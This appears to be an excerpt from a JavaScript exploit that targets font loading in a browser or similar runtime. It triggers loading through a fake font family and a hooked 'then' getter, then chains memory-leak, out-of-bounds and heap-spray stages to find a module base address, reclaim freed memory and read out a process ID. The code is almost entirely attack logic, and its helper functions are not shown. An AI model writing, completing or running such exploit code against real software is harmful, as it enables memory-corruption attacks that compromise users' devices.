//#region Trigger
function checkTrigger() {
  const family = 'galberik_2_0_fake_font_trigger';
  const before = thenGetterCalls();
  addFamily(family, null);
  installThenGetter(() => {});
  try {
    measure(family, 10);
  } finally {
    restoreThenGetter();
  }
  const getterCalls = thenGetterCalls() - before;
  if (!(getterCalls > 0)) fail('Unable to trigger font loading', { getterCalls });
}
//#endregion
//#region Flow
function autoCalibrate() {
  const runtime = {
    keysInGetter: TUNING.keysInGetter,
    spray: TUNING.spray,
    finalSpray: TUNING.finalSpray,
    chunk: null,
    oobBase: null,
    moduleBase: null,
    requestAddr: null,
  };
  checkTrigger();
  runStageLeak(runtime);
  stageOob(runtime);
  if (runtime.oobBase === null) fail('Unable to derive OOB base');
  leakModuleBase(runtime);
  logger.info(`Module base: ${toHex(runtime.moduleBase)}`);
  const layout = activeLayout();
  const requestAddr = BigInt(runtime.chunk) + BigInt(layout.dataDelta) + BigInt(layout.inlineRequestOffset);
  if (requestAddr <= 0n) fail('Unable to resolve request address: ' + toHex(requestAddr));
  runtime.requestAddr = requestAddr;
  if (!runtime.moduleBase) fail('Unable to locate module base');
  dropStringRefs();
  gcPressure();
  const spray = stageFinalSpray(runtime);
  if (spray.length !== runtime.finalSpray || !spray.every((item) => item.length === layout.chars)) {
    fail('Unable to prepare final spray', { expected: runtime.finalSpray });
  }
  const family = 'galberik_2_0_fake_font_final';
  const result = runFinalRound(runtime, family);
  if (!result.ok) fail('Unable to reclaim final round', result.diag ?? null);
  let processId = null;
  for (const item of spray) {
    let value = 0n;
    for (let j = 7; j >= 0; j -= 1) {
      value = (value << 8n) | BigInt(item.charCodeAt(layout.objects.r1 + j) & 0xff);
    }
    if (value !== 0n) {
      processId = value;
      break;
    }
  }
  logger.info(`Process ID: ${processId ?? 'unknown'}`);
  logger.info(`Notification sent: ${NOTIFY_TEXT}`);
}
//#endregion
